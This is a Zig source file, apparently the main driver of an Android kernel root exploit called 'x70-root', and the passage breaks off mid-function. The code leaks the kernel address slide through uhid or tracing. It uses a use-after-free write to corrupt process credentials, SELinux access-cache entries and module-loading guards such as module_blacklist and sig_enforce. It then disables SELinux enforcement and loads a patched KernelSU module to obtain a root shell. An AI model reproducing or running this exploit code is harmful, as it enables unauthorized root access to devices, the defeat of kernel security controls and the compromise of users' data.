const std = @import("std");
const linux = std.os.linux;
const sys = @import("sys.zig");
const config = @import("config.zig");
const uhid = @import("uhid.zig");
const uaf = @import("uaf.zig");
const trace = @import("trace.zig");
const elf = @import("elf.zig");
const ksu = @import("ksu.zig");
const proto = @import("proto.zig");

const Options = struct {
    spray_n: usize = 4096,
    spread_ms: i64 = 300,
    cpu: u32 = 0,
    profile_path: ?[*:0]const u8 = null,
    ko_path: [*:0]const u8 = config.DEFAULT_KO,
    syms_path: ?[*:0]const u8 = null,
    ksud_path: [*:0]const u8 = config.DEFAULT_KSUD,
    slide: ?u64 = null,
    leak_only: bool = false,
    leak_mode: ?config.LeakMode = null,
    patch_only: bool = false,
    patch_out: [*:0]const u8 = config.PATCHED_KO,
};

fn usage() void {
    sys.log("usage: x70-root --profile PATH --syms PATH\n" ++
        "  [--spray N] [--spread N MS] [--cpu N] [--ko PATH] [--ksud PATH]\n" ++
        "  [--leak-mode auto|uhid|trace] [--trace-leak] [--slide HEX]\n" ++
        "  [--leak-only] [--patch-only [--patch-out PATH]]\n" ++
        "  (--syms is not required with --leak-only)\n", .{});
}

fn readText(path: [*:0]const u8, buf: []u8) []const u8 {
    const n = sys.readFileInto(path, buf) orelse return buf[0..0];
    return std.mem.trimEnd(u8, buf[0..n], "\r\n\x00");
}

fn resolvePath(name: [*:0]const u8, buf: *[512]u8) [*:0]const u8 {
    if (sys.c.access(name, 0) == 0) return name;
    const s = std.mem.span(name);
    if (std.mem.indexOfScalar(u8, s, '/') != null) return name;

    var exe_buf: [512]u8 = undefined;
    const n = sys.c.readlink("/proc/self/exe", &exe_buf, exe_buf.len);
    if (n <= 0) return name;
    const exe = exe_buf[0..@intCast(n)];
    var dir = exe[0..(std.mem.lastIndexOfScalar(u8, exe, '/') orelse return name)];
    var depth: usize = 0;
    while (depth < 4) : (depth += 1) {
        const out = std.mem.printSentinel(buf, "{s}/{s}", .{ dir, s }, 0) catch return name;
        if (sys.c.access(out, 0) == 0) return out;
        const cut = std.mem.lastIndexOfScalar(u8, dir, '/') orelse break;
        if (cut == 0) break;
        dir = dir[0..cut];
    }
    return name;
}

fn logDiagnostics() void {
    var vb: [200]u8 = undefined;
    const ver = readText("/proc/version", &vb);
    if (ver.len > 0) sys.log("[*] kernel_build={s}\n", .{ver}) else sys.log("[*] kernel_build unreadable\n", .{});

    var cb: [2048]u8 = undefined;
    const cmd = readText("/proc/cmdline", &cb);
    if (cmd.len == 0) {
        sys.log("[*] cmdline unreadable\n", .{});
        return;
    }
    if (std.mem.indexOf(u8, cmd, "module_blacklist=")) |idx| {
        const rest = cmd[idx + 17 ..];
        const len = std.mem.indexOfAny(u8, rest, " \n") orelse rest.len;
        sys.log("[*] cmdline module_blacklist={s}\n", .{rest[0..len]});
    } else sys.log("[*] cmdline module_blacklist absent\n", .{});
    if (std.mem.indexOf(u8, cmd, "protected_module_names_list=")) |idx| {
        const rest = cmd[idx + 28 ..];
        const len = std.mem.indexOfAny(u8, rest, " \n") orelse rest.len;
        sys.log("[*] cmdline protected_module_names_list={s}\n", .{rest[0..len]});
    } else sys.log("[*] cmdline protected_module_names_list absent\n", .{});
}

fn prepareProofFiles() void {
    const paths = [_][*:0]const u8{ config.OUT_FINAL, config.OUT_EXEC, config.OUT_SH, config.OUT_KSU };
    for (paths) |p| {
        sys.unlink(p);
        const fd = sys.c.open(p, sys.O_CREAT | sys.O_WRONLY | sys.O_CLOEXEC, 0o666);
        if (fd >= 0) {
            _ = sys.c.fchmod(fd, 0o666);
            _ = sys.c.close(fd);
        }
    }
}

fn cleanupCoordination() void {
    sys.unlink(config.GO_FLAG);
    sys.unlink(config.CFG_PATH);
    sys.unlink(config.PATCHED_KO);
    sys.unlink("/data/local/tmp/kernelsu.ko");
    const logs = [_][*:0]const u8{ config.OUT_FINAL, config.OUT_EXEC, config.OUT_SH, config.OUT_KSU };
    for (logs) |p| sys.unlink(p);
}

fn fileHasContent(path: [*:0]const u8, needle: []const u8) bool {
    const data = sys.readFileAlloc(path) orelse return false;
    defer sys.allocator.free(data);
    return std.mem.indexOf(u8, data, needle) != null;
}

fn childInKsuDomain(pid: c_int) bool {
    var pb: [64]u8 = undefined;
    const p = std.mem.printSentinel(&pb, "/proc/{d}/attr/current", .{pid}, 0) catch return false;
    var b: [128]u8 = undefined;
    const n = sys.readFileInto(p, &b) orelse return false;
    return std.mem.indexOf(u8, b[0..n], ":ksu:") != null;
}

fn spawnWaitChild(cpu: u32, go_out: *c_int, st_out: *c_int) ?c_int {
    var go: [2]c_int = undefined;
    var st: [2]c_int = undefined;
    if (sys.c.pipe(&go) != 0) return null;
    if (sys.c.pipe(&st) != 0) {
        _ = sys.c.close(go[0]);
        _ = sys.c.close(go[1]);
        return null;
    }
    const p = sys.c.fork();
    if (p == 0) {
        _ = sys.c.close(go[1]);
        _ = sys.c.close(st[0]);
        _ = sys.setSingleCpu(cpu);
        const g2 = sys.c.fcntl(go[0], sys.F_DUPFD, 20);
        const s2 = sys.c.fcntl(st[1], sys.F_DUPFD, 20);
        if (g2 < 0 or s2 < 0) sys.c._exit(125);
        _ = sys.c.close(go[0]);
        _ = sys.c.close(st[1]);
        _ = sys.c.dup2(g2, 3);
        _ = sys.c.close(g2);
        _ = sys.c.dup2(s2, 4);
        _ = sys.c.close(s2);
        var ch: u8 = 0;
        if (sys.c.read(3, std.mem.asBytes(&ch).ptr, 1) != 1) sys.c._exit(126);
        const argv = [_][*:0]const u8{ "x70-root", "wait" };
        _ = sys.execvZ("/proc/self/exe", &argv);
        sys.c._exit(127);
    }
    if (p < 0) {
        _ = sys.c.close(go[0]);
        _ = sys.c.close(go[1]);
        _ = sys.c.close(st[0]);
        _ = sys.c.close(st[1]);
        return null;
    }
    _ = sys.c.close(go[0]);
    _ = sys.c.close(st[1]);
    go_out.* = go[1];
    st_out.* = st[0];
    return p;
}

fn avcTrigger(profile: *const config.Profile) proto.AvcReply {
    var rb: proto.AvcReply = std.mem.zeroes(proto.AvcReply);
    const tb = sys.allocator.alloc(u8, config.TRACE_BUF_BYTES) catch return rb;
    defer sys.allocator.free(tb);

    const cpu = sys.schedGetCpu();
    const e0 = trace.childAvcEntries();
    trace.state.avc_records = 0;
    trace.state.avc_npts = 0;
    trace.state.avc_site_hit = false;
    trace.state.avc_last_ptr = 0;

    var open_ok: u32 = 0;
    var oerr: u32 = 0;
    const ef = sys.c.open("/sys/fs/selinux/enforce", sys.O_WRONLY | sys.O_CLOEXEC, 0);
    if (ef < 0) {
        oerr = @intCast(sys.errno());
    } else open_ok = 1;

    var enf0: i32 = -1;
    var probe: i32 = -2;
    if (open_ok != 0) enf0 = trace.selinuxEnforceNow();
    if (open_ok != 0 and enf0 == 1) {
        const pf = sys.c.open("/sys/fs/selinux/enforce", sys.O_WRONLY | sys.O_CLOEXEC, 0);
        if (pf >= 0) {
            sys.setErrno(0);
            const w = sys.c.write(pf, "1", 1);
            probe = if (w == 1) 1 else -sys.errno();
            _ = sys.c.close(pf);
        }
    }

    const onfd = sys.c.open(config.TR_PATH ++ "/tracing_on", sys.O_WRONLY | sys.O_CLOEXEC, 0);
    var wok: u32 = 0;
    var werr: u32 = 0;
    var ton: u32 = 0;
    var retried: u32 = 0;
    var tn: isize = 0;
    var node: u64 = 0;
    var cpu_after: i32 = -1;

    if (open_ok != 0 and onfd >= 0) {
        trace.traceReset();
        ton = if (sys.c.write(onfd, "1", 1) == 1) 1 else 0;
        if (ton != 0) {
            sys.setErrno(0);
            const w = sys.c.write(ef, "0", 1);
            wok = if (w == 1) 1 else 0;
            werr = if (wok != 0) 0 else @intCast(sys.errno());
            if (wok == 0 and werr == sys.EINVAL) {
                const ef2 = sys.c.open("/sys/fs/selinux/enforce", sys.O_WRONLY | sys.O_CLOEXEC, 0);
                retried = 1;
                if (ef2 >= 0) {
                    sys.setErrno(0);
                    const w2 = sys.c.write(ef2, "0\n", 2);
                    wok = if (w2 == 2) 1 else 0;
                    werr = if (wok != 0) 0 else @intCast(sys.errno());
                    _ = sys.c.close(ef2);
                }
            }
            _ = sys.c.write(onfd, "0", 1);
        } else {
            _ = sys.c.write(onfd, "0", 1);
        }
        _ = sys.c.close(onfd);
        cpu_after = @intCast(sys.schedGetCpu());
        tn = trace.traceReadCpu(cpu, tb);
        if (tn > 0) {
            _ = trace.traceAvcPtr(tb[0..@intCast(tn)], sys.c.getpid(), profile);
            node = trace.state.avc_last_ptr;
        }
    } else if (onfd >= 0) {
        _ = sys.c.close(onfd);
    }
    const e1 = trace.childAvcEntries();
    sys.log("[child] avc trigger open={d} errno={d} fsuid={d} wok={d} werr={d} ton={d} retry={d} enf0={d} probe={d} cpu={d}/{d} e={d}>{d} node=0x{x} tn={d} commit={d} pidrecs={d} records={d} site_hit={d} cands={d}\n", .{
        open_ok,                                          oerr,                 trace.childFsuid(), wok, werr, ton, retried,                     enf0,                     probe,
        cpu,                                              cpu_after,            e0,                 e1,  node, tn,  trace.state.avc_page_commit, trace.state.avc_pid_recs, trace.state.avc_records,
        @as(u32, if (trace.state.avc_site_hit) 1 else 0), trace.state.avc_npts,
    });
    var k: usize = 0;
    while (k < trace.state.avc_npts) : (k += 1) {
        sys.log("[child] avc cand[{d}]=0x{x} site=0x{x}\n", .{ k, trace.state.avc_ptrs[k], trace.state.avc_sites[k] });
    }

    rb.n = @intCast(trace.state.avc_npts);
    k = 0;
    while (k < rb.n) : (k += 1) rb.nodes[k] = trace.state.avc_ptrs[k];
    rb.last = node;
    rb.open_ok = open_ok;
    rb.oerr = oerr;
    rb.fsuid = trace.childFsuid();
    rb.wok = wok;
    rb.werr = werr;
    rb.enf0 = @bitCast(enf0);
    rb.probe = @bitCast(probe);
    if (ef >= 0) _ = sys.c.close(ef);
    return rb;
}

fn retrySetenforce() u32 {
    var oe: u32 = 0;
    sys.setErrno(0);
    var ef = sys.c.open("/sys/fs/selinux/enforce", sys.O_WRONLY | sys.O_CLOEXEC, 0);
    if (ef >= 0) {
        sys.setErrno(0);
        if (sys.c.write(ef, "0", 1) != 1 and sys.errno() == sys.EINVAL) {
            _ = sys.c.close(ef);
            ef = sys.c.open("/sys/fs/selinux/enforce", sys.O_WRONLY | sys.O_CLOEXEC, 0);
            if (ef >= 0) {
                _ = sys.c.write(ef, "0\n", 2);
                _ = sys.c.close(ef);
            }
        } else {
            _ = sys.c.close(ef);
        }
    } else {
        oe = @intCast(sys.errno());
    }
    const enf = trace.selinuxEnforceNow();
    sys.log("[child] avc retry open={d} errno={d} enforce={d}\n", .{ @as(u32, if (ef >= 0) 1 else 0), oe, enf });
    return @bitCast(enf);
}

fn moduleLoadAttempt(profile: *const config.Profile) proto.ModuleReply {
    var mr: proto.ModuleReply = std.mem.zeroes(proto.ModuleReply);
    const fd = sys.c.open(config.PATCHED_KO, sys.O_RDONLY | sys.O_CLOEXEC, 0);
    if (fd < 0) {
        mr.rc = -1;
        mr.err = @intCast(sys.errno());
        return mr;
    }
    mr.open_ok = 1;
    const tb = sys.allocator.alloc(u8, config.TRACE_BUF_BYTES) catch {
        _ = sys.c.close(fd);
        mr.rc = -1;
        mr.err = sys.ENOMEM;
        return mr;
    };
    defer sys.allocator.free(tb);

    const cpu = sys.schedGetCpu();
    const onfd = sys.c.open(config.TR_PATH ++ "/tracing_on", sys.O_WRONLY | sys.O_CLOEXEC, 0);
    trace.state.avc_records = 0;
    trace.state.avc_npts = 0;
    trace.state.avc_site_hit = false;
    trace.state.avc_last_ptr = 0;
    if (onfd >= 0) {
        trace.traceReset();
        if (sys.c.write(onfd, "1", 1) == 1) {
            const raw = linux.syscall3(.finit_module, @intCast(fd), @intFromPtr("allow_shell=1"), 0);
            const d = sys.decodeSys(raw);
            mr.rc = if (d.err != 0) -1 else 0;
            mr.err = @intCast(d.err);
            _ = sys.c.write(onfd, "0", 1);
        } else {
            mr.rc = -1;
            mr.err = @intCast(sys.errno());
            _ = sys.c.write(onfd, "0", 1);
        }
        _ = sys.c.close(onfd);
        const tn = trace.traceReadCpu(cpu, tb);
        if (tn > 0) {
            _ = trace.traceAvcPtr(tb[0..@intCast(tn)], sys.c.getpid(), profile);
            mr.n = @intCast(trace.state.avc_npts);
            mr.last = trace.state.avc_last_ptr;
            var k: usize = 0;
            while (k < mr.n and k < mr.nodes.len) : (k += 1) mr.nodes[k] = trace.state.avc_ptrs[k];
        }
    } else {
        mr.rc = -1;
        mr.err = sys.ENOMEM;
    }
    _ = sys.c.close(fd);
    return mr;
}

fn childFinalStage() void {
    const of = sys.c.open(config.OUT_KSU, sys.O_CREAT | sys.O_WRONLY | sys.O_TRUNC | sys.O_CLOEXEC, 0o644);
    if (of >= 0) {
        _ = sys.c.dup2(of, 1);
        _ = sys.c.dup2(of, 2);
        if (of > 2) _ = sys.c.close(of);
    }
    sys.log("CHILD_FINAL pid={d} uid={d}\n", .{ sys.c.getpid(), sys.c.getuid() });
    ksu.childStage();

    var exec_status: i32 = -2;
    const p = sys.c.fork();
    if (p == 0) {
        const xf = sys.c.open(config.OUT_EXEC, sys.O_CREAT | sys.O_WRONLY | sys.O_TRUNC | sys.O_CLOEXEC, 0o644);
        if (xf >= 0) {
            _ = sys.c.dup2(xf, 1);
            _ = sys.c.dup2(xf, 2);
            if (xf > 2) _ = sys.c.close(xf);
        }
        const nf = sys.c.open("/dev/null", sys.O_RDONLY | sys.O_CLOEXEC, 0);
        if (nf >= 0) {
            _ = sys.c.dup2(nf, 0);
            if (nf > 2) _ = sys.c.close(nf);
        }
        var fd: c_int = 3;
        while (fd < 64) : (fd += 1) _ = sys.c.close(fd);
        const argv = [_][*:0]const u8{"getenforce"};
        _ = sys.execvZ("/system/bin/getenforce", &argv);
        sys.c._exit(111);
    }
    if (p > 0) {
        var ws: c_int = 0;
        _ = sys.c.waitpid(p, &ws, 0);
        exec_status = ws;
    }

    const pf = sys.c.open(config.OUT_FINAL, sys.O_CREAT | sys.O_WRONLY | sys.O_TRUNC | sys.O_CLOEXEC, 0o644);
    if (pf >= 0) {
        var ctx_buf: [128]u8 = undefined;
        const ctx = readText("/proc/self/attr/current", &ctx_buf);
        var sb: [4096]u8 = undefined;
        const status = readText("/proc/self/status", &sb);
        var caps_buf: [768]u8 = undefined;
        var cap_len: usize = 0;
        const keys = [_][]const u8{ "CapInh:", "CapPrm:", "CapEff:", "CapBnd:" };
        for (keys) |key| {
            if (std.mem.indexOf(u8, status, key)) |idx| {
                const rest = status[idx..];
                const e = std.mem.indexOfScalar(u8, rest, '\n') orelse rest.len;
                const line = rest[0..e];
                if (cap_len + line.len + 2 < caps_buf.len) {
                    @memcpy(caps_buf[cap_len .. cap_len + line.len], line);
                    cap_len += line.len;
                    caps_buf[cap_len] = '\n';
                    cap_len += 1;
                }
            }
        }
        var out: [1024]u8 = undefined;
        const msg = std.fmt.bufPrint(
            &out,
            "CHILD uid={d} euid={d} gid={d} pid={d}\n" ++
                "ctx={s}\n{s}" ++
                "exec_status=0x{x} (0=ran, status<<8 =failed, low7=signal)\n",
            .{ sys.c.getuid(), sys.c.geteuid(), sys.c.getgid(), sys.c.getpid(), ctx, caps_buf[0..cap_len], @as(u32, @bitCast(exec_status)) },
        ) catch out[0..0];
        if (msg.len > 0) _ = sys.writeAll(pf, msg);
        _ = sys.c.close(pf);
    }

    const shf = sys.c.open(config.OUT_SH, sys.O_CREAT | sys.O_WRONLY | sys.O_TRUNC | sys.O_CLOEXEC, 0o644);
    if (shf >= 0) {
        _ = sys.c.dup2(shf, 1);
        _ = sys.c.dup2(shf, 2);
        if (shf > 2) _ = sys.c.close(shf);
    }
    const nf = sys.c.open("/dev/null", sys.O_RDONLY | sys.O_CLOEXEC, 0);
    if (nf >= 0) {
        _ = sys.c.dup2(nf, 0);
        if (nf > 2) _ = sys.c.close(nf);
    }
    var cfd: c_int = 3;
    while (cfd < 64) : (cfd += 1) _ = sys.c.close(cfd);
    const cmd = "id; echo ---; getenforce; echo ---; cat /proc/self/attr/current; echo ---; grep -E '^(Uid|Gid|CapInh|CapPrm|CapEff|CapBnd):' /proc/self/status";
    const argv = [_][*:0]const u8{ "sh", "-c", cmd };
    _ = sys.execvZ("/system/bin/sh", &argv);
    sys.c._exit(3);
}

fn waitChildMain() u8 {
    var profile = config.Profile{};
    const envp = sys.c.getenv("X70_PROFILE") orelse {
        sys.log("[-] child: X70_PROFILE missing\n", .{});
        return 1;
    };
    config.loadProfile(envp, &profile) catch {
        sys.log("[-] child: profile load failed: {s}\n", .{std.mem.span(envp)});
        return 1;
    };

    var hello: u32 = config.CHILD_HELLO;
    _ = sys.c.write(4, std.mem.asBytes(&hello), @sizeOf(u32));
    while (true) {
        var cmd: u8 = 0;
        const n = sys.c.read(3, std.mem.asBytes(&cmd).ptr, 1);
        if (n <= 0) {
            sys.sleepMs(10);
            continue;
        }
        if (cmd == 'X') {
            var i: usize = 0;
            while (i < 1200) : (i += 1) {
                const gf = sys.c.open(config.GO_FLAG, sys.O_RDONLY | sys.O_CLOEXEC, 0);
                if (gf >= 0) {
                    var gb: u8 = 0;
                    _ = sys.c.read(gf, std.mem.asBytes(&gb).ptr, 1);
                    _ = sys.c.close(gf);
                    break;
                }
                sys.sleepMs(100);
            }
            childFinalStage();
            sys.c._exit(3);
        } else if (cmd == 'E') {
            var eu: u32 = sys.c.geteuid();
            _ = sys.c.write(4, std.mem.asBytes(&eu), @sizeOf(u32));
        } else if (cmd == 'C') {
            var caps: [2]u64 = .{ 0, 0 };
            trace.readCaps(&caps);
            _ = sys.c.write(4, std.mem.asBytes(&caps), @sizeOf([2]u64));
        } else if (cmd == 'B') {
            var rb = avcTrigger(&profile);
            _ = sys.c.write(4, std.mem.asBytes(&rb), @sizeOf(proto.AvcReply));
        } else if (cmd == 'R') {
            var enf = retrySetenforce();
            _ = sys.c.write(4, std.mem.asBytes(&enf), @sizeOf(u32));
        } else if (cmd == 'L') {
            var mr = moduleLoadAttempt(&profile);
            sys.log("[child] module L rc={d} errno={d} cands={d}\n", .{ mr.rc, mr.err, mr.n });
            _ = sys.c.write(4, std.mem.asBytes(&mr), @sizeOf(proto.ModuleReply));
            if (mr.rc == 0) {
                ksu.preloaded = true;
                childFinalStage();
                sys.c._exit(3);
            }
        } else if (cmd == 'Q') {
            sys.c._exit(0);
        }
    }
}

fn avcTry(go: c_int, st: c_int, profile: *const config.Profile, cred: u64, spray_n: usize, spread_ms: i64, rounds: usize) bool {
    var round: usize = 0;
    while (round < rounds) : (round += 1) {
        var rb: proto.AvcReply = std.mem.zeroes(proto.AvcReply);
        if (!sys.writeAll(go, "B")) return false;
        if (!sys.readFull(st, std.mem.asBytes(&rb))) return false;
        sys.log("[*] avc: round {d} open={d} errno={d} fsuid={d} wok={d} werr={d} enf0={d} probe={d} cands={d}\n", .{
            round + 1, rb.open_ok, rb.oerr, rb.fsuid, rb.wok, rb.werr, @as(i32, @bitCast(rb.enf0)), @as(i32, @bitCast(rb.probe)), rb.n,
        });
        if (rb.open_ok != 0 and rb.enf0 == 1 and rb.probe == 1 and rb.wok == 0 and rb.werr == sys.EINVAL and rb.n == 0) {
            trace.state.avc_vendor_block = true;
        }
        if (rb.open_ok != 0 and rb.enf0 == 0) {
            sys.log("[*] avc: already permissive (child read 0)\n", .{});
            return true;
        }
        if (rb.open_ok != 0 and rb.wok != 0) {
            sys.log("[*] avc: setenforce write already allowed\n", .{});
            return true;
        }
        if (rb.open_ok == 0) {
            _ = uaf.directUafWriteSyn(profile, cred + profile.cred_fsuid_off, spray_n, spread_ms);
            uaf.sprayDrain();
            continue;
        }
        if (rb.n == 0) {
            sys.log("[*] avc: setenforce decision cached, no node in window\n", .{});
            return false;
        }
        const node = if (rb.last != 0) rb.last else rb.nodes[rb.n - 1];
        sys.log("[*] avc: patch last node=0x{x} (of {d})\n", .{ node, rb.n });
        var t: usize = 0;
        while (t < 4) : (t += 1) {
            _ = uaf.directUafWrite(profile, node + 28, spray_n, spread_ms);
            uaf.sprayDrain();
            if (!sys.writeAll(go, "R")) return false;
            var enf: u32 = 0xffffffff;
            if (!sys.readFull(st, std.mem.asBytes(&enf))) return false;
            sys.log("[*] avc: flags retry {d} enforce={d}\n", .{ t + 1, enf });
            if (enf == 0) return true;
        }
    }
    return false;
}

fn moduleGrant(go: c_int, st: c_int, child: c_int, profile: *const config.Profile, uaf_addr: u64, spray_n: usize, spread_ms: i64, slide: u64) bool {
    var round: usize = 0;
    while (round < 5) : (round += 1) {
        var mr: proto.ModuleReply = std.mem.zeroes(proto.ModuleReply);
        if (!sys.writeAll(go, "L")) return false;
        if (!sys.readFullTo(st, std.mem.asBytes(&mr), 15000)) {
            sys.log("[*] module: no reply to load attempt\n", .{});
            if (childInKsuDomain(child)) return true;
            return false;
        }
        sys.log("[*] module: load open={d} rc={d} errno={d} cands={d}\n", .{ mr.open_ok, mr.rc, mr.err, mr.n });
        if (mr.rc == 0 or childInKsuDomain(child)) {
            sys.log("[+] module: finit_module accepted (Enforcing kept)\n", .{});
            return true;
        }
        if (mr.open_ok == 0) {
            sys.log("[-] module: cannot open the patched ko\n", .{});
            return false;
        }
        if (mr.err != sys.EACCES) {
            if (mr.err == sys.EPERM and profile.module_blacklist != 0) {
                sys.log("[*] module: EPERM; module_blacklist re-clear 4x\n", .{});
                uaf.uafClearZero(profile, profile.module_blacklist +% slide, 4, spray_n, spread_ms, "module_blacklist(retry)");
                continue;
            }
            if (mr.err == sys.EKEYREJECTED and profile.sig_enforce != 0) {
                sys.log("[*] module: EKEYREJECTED; sig_enforce re-clear 4x\n", .{});
                uaf.uafClearZero(profile, profile.sig_enforce +% slide, 4, spray_n, spread_ms, "sig_enforce(retry)");
                continue;
            }
            sys.log("[-] module: finit_module errno={d} (past SELinux)\n", .{mr.err});
            return false;
        }
        if (mr.n == 0) {
            if (uaf_addr == 0) return false;
            sys.log("[*] module: decisions cached, evicting\n", .{});
            if (!trace.avcEvictAndRestore(profile, uaf_addr, config.AVC_THRESHOLD_HIGH, spray_n, spread_ms)) return false;
            continue;
        }
        var k: usize = 0;
        while (k < mr.n and k < mr.nodes.len) : (k += 1) {
            sys.log("[*] module: patch node=0x{x} (of {d})\n", .{ mr.nodes[k], mr.n });
            _ = uaf.directUafWrite(profile, mr.nodes[k] + 28, spray_n, spread_ms);
            uaf.sprayDrain();
        }
    }
    return false;
}

fn streamKsuOut(printed: *usize) void {
    const data = sys.readFileAlloc(config.OUT_KSU) orelse return;
    defer sys.allocator.free(data);
    var line_no: usize = 0;
    var pos: usize = 0;
    while (std.mem.indexOfScalarPos(u8, data, pos, '\n')) |nl| {
        const line = data[pos..nl];
        if (line_no >= printed.* and line.len > 0) sys.log("[ksu] {s}\n", .{line});
        line_no += 1;
        pos = nl + 1;
    }
    if (line_no > printed.*) printed.* = line_no;
}

fn printFile(path: [*:0]const u8) void {
    const data = sys.readFileAlloc(path) orelse {
        sys.log("[-] no {s}\n", .{std.mem.span(path)});
        return;
    };
    defer sys.allocator.free(data);
    const n = @min(data.len, 2048);
    sys.log("---- {s} ----\n{s}\n---------------------\n", .{ std.mem.span(path), data[0..n] });
    sys.unlink(path);
}

pub fn main(init: std.process.Init.Minimal) u8 {
    var argv_buf: [32][:0]const u8 = undefined;
    var argc: usize = 0;
    var it = init.args.iterate();
    while (it.next()) |a| {
        if (argc < argv_buf.len) {
            argv_buf[argc] = a;
            argc += 1;
        }
    }
    if (argc > 1 and std.mem.eql(u8, argv_buf[1], "wait")) return waitChildMain();

    _ = sys.c.dup2(1, 2);
    var opts = Options{};
    var i: usize = 1;
    while (i < argc) : (i += 1) {
        const a = argv_buf[i];
        if (std.mem.eql(u8, a, "--spray") and i + 1 < argc) {
            i += 1;
            opts.spray_n = std.fmt.parseInt(usize, argv_buf[i], 0) catch return 2;
        } else if (std.mem.eql(u8, a, "--spread") and i + 2 < argc) {
            i += 1;
            opts.spray_n = std.fmt.parseInt(usize, argv_buf[i], 0) catch return 2;
            i += 1;
            opts.spread_ms = std.fmt.parseInt(i64, argv_buf[i], 0) catch return 2;
        } else if (std.mem.eql(u8, a, "--cpu") and i + 1 < argc) {
            i += 1;
            opts.cpu = std.fmt.parseInt(u32, argv_buf[i], 0) catch return 2;
        } else if (std.mem.eql(u8, a, "--profile") and i + 1 < argc) {
            i += 1;
            opts.profile_path = argv_buf[i].ptr;
        } else if (std.mem.eql(u8, a, "--ko") and i + 1 < argc) {
            i += 1;
            opts.ko_path = argv_buf[i].ptr;
        } else if (std.mem.eql(u8, a, "--syms") and i + 1 < argc) {
            i += 1;
            opts.syms_path = argv_buf[i].ptr;
        } else if (std.mem.eql(u8, a, "--ksud") and i + 1 < argc) {
            i += 1;
            opts.ksud_path = argv_buf[i].ptr;
        } else if (std.mem.eql(u8, a, "--slide") and i + 1 < argc) {
            i += 1;
            opts.slide = std.fmt.parseInt(u64, argv_buf[i], 0) catch return 2;
        } else if (std.mem.eql(u8, a, "--leak-only")) {
            opts.leak_only = true;
        } else if (std.mem.eql(u8, a, "--leak-mode") and i + 1 < argc) {
            i += 1;
            opts.leak_mode = config.parseLeakMode(argv_buf[i]) catch return 2;
        } else if (std.mem.eql(u8, a, "--trace-leak")) {
            opts.leak_mode = .trace;
        } else if (std.mem.eql(u8, a, "--patch-only")) {
            opts.patch_only = true;
        } else if (std.mem.eql(u8, a, "--patch-out") and i + 1 < argc) {
            i += 1;
            opts.patch_out = argv_buf[i].ptr;
        } else if (std.mem.eql(u8, a, "--help") or std.mem.eql(u8, a, "-h")) {
            usage();
            return 0;
        } else {
            usage();
            return 2;
        }
    }

    const profile_arg = opts.profile_path orelse {
        sys.log("[-] --profile PATH is required\n", .{});
        usage();
        return 2;
    };

    var rel_buf: [128]u8 = undefined;
    const release = sys.kernelRelease(&rel_buf);

    if (opts.patch_only) {
        if (release.len == 0) {
            sys.log("[-] uname release unavailable\n", .{});
            return 1;
        }
        const syms_arg = opts.syms_path orelse {
            sys.log("[-] --syms PATH is required with --patch-only\n", .{});
            usage();
            return 2;
        };
        var prof_buf0: [512]u8 = undefined;
        var syms_buf0: [512]u8 = undefined;
        var ko_buf0: [512]u8 = undefined;
        const pp = resolvePath(profile_arg, &prof_buf0);
        const sp = resolvePath(syms_arg, &syms_buf0);
        const ko = resolvePath(opts.ko_path, &ko_buf0);
        var prof = config.Profile{};
        config.loadProfile(pp, &prof) catch {
            sys.log("[-] profile load failed: {s}\n", .{std.mem.span(pp)});
            return 1;
        };
        const rn: ?[]const u8 = if (prof.module_blacklist != 0) "kernelsu_lkm" else null;
        elf.patchKo(ko, opts.patch_out, sp, opts.slide orelse 0, release, rn) catch return 1;
        return 0;
    }

    var cd_buf: [128]u8 = undefined;
    const ctx = readText("/proc/self/attr/current", &cd_buf);
    sys.setErrno(0);
    const ua = sys.c.access("/dev/uhid", 6);
    sys.log("[*] uid={d} ctx={s} uhid={s} errno={d}\n", .{ sys.c.getuid(), ctx, if (ua == 0) "ok" else "denied", sys.errno() });

    var prof_buf: [512]u8 = undefined;
    var ko_buf: [512]u8 = undefined;
    var syms_buf: [512]u8 = undefined;
    var ksud_buf: [512]u8 = undefined;
    const profile_path = resolvePath(profile_arg, &prof_buf);
    opts.ko_path = resolvePath(opts.ko_path, &ko_buf);
    opts.ksud_path = resolvePath(opts.ksud_path, &ksud_buf);
    _ = sys.c.setenv("X70_PROFILE", profile_path, 1);

    var profile = config.Profile{};
    config.loadProfile(profile_path, &profile) catch {
        sys.log("[-] profile load failed: {s}\n", .{std.mem.span(profile_path)});
        return 1;
    };
    const profile_src = std.mem.span(profile_path);
    if (opts.slide) |s| {
        profile.slide = s;
        profile.have_slide = true;
    }
    sys.log("[*] profile={s} leak_mode={s} uhid_worker=0x{x} uhid_alts={d} kaslr_idx={d} trace_link=0x{x} trace_req={d} trace_site=0x{x} dev_vals={d} cred_req={d} euid_off=0x{x} cap=0x{x}/0x{x}/0x{x} fsuid_off=0x{x}\n", .{
        profile_src,              @tagName(profile.leak_mode),
        profile.uhid.worker_link, profile.uhid.n_worker_link_alt,
        profile.uhid.kaslr_idx,   profile.trace.link,
        profile.trace.req,        profile.trace.site_low21,
        profile.dev_vals,         profile.cred_req,
        profile.cred_euid_off,    profile.cred_cap1,
        profile.cred_cap2,        profile.cred_cap3,
        profile.cred_fsuid_off,
    });
    logDiagnostics();
    sys.log("[*] spray={d} spread={d}ms\n", .{ opts.spray_n, opts.spread_ms });

    cleanupCoordination();
    prepareProofFiles();

    if (!sys.setSingleCpu(opts.cpu)) {
        sys.log("[-] sched_setaffinity cpu={d} errno={d}\n", .{ opts.cpu, sys.errno() });
        return 1;
    }

    var slide: u64 = 0;
    var used_trace = false;
    var leak_ok = false;
    if (profile.have_slide) {
        slide = profile.slide;
        leak_ok = true;
        sys.log("[+] slide (profile) = 0x{x}\n", .{slide});
    } else {
        const mode = opts.leak_mode orelse profile.leak_mode;
        const uhid_configured = profile.uhid.worker_link != 0 or profile.uhid.n_worker_link_alt != 0;
        const trace_configured = profile.trace.link != 0 and profile.trace.req != 0 and profile.trace.site_low21 != 0;
        if (mode == .uhid) {
            sys.log("[*] KASLR leak mode: uhid\n", .{});
            leak_ok = uhid.leakSlide(&profile, &slide);
        } else if (mode == .trace) {
            sys.log("[*] KASLR leak mode: trace\n", .{});
            used_trace = true;
            leak_ok = trace.leakSlide(&profile, opts.cpu, &slide);
        } else {
            if (uhid_configured) {
                sys.log("[*] KASLR leak mode: auto (uhid first)\n", .{});
                leak_ok = uhid.leakSlide(&profile, &slide);
            } else {
                sys.log("[*] KASLR leak: uhid not configured, skipping\n", .{});
            }
            if (!leak_ok and trace_configured) {
                sys.log("[*] UHID leak unavailable/failed; trying trace-leak fallback\n", .{});
                used_trace = true;
                leak_ok = trace.leakSlide(&profile, opts.cpu, &slide);
            } else if (!leak_ok) {
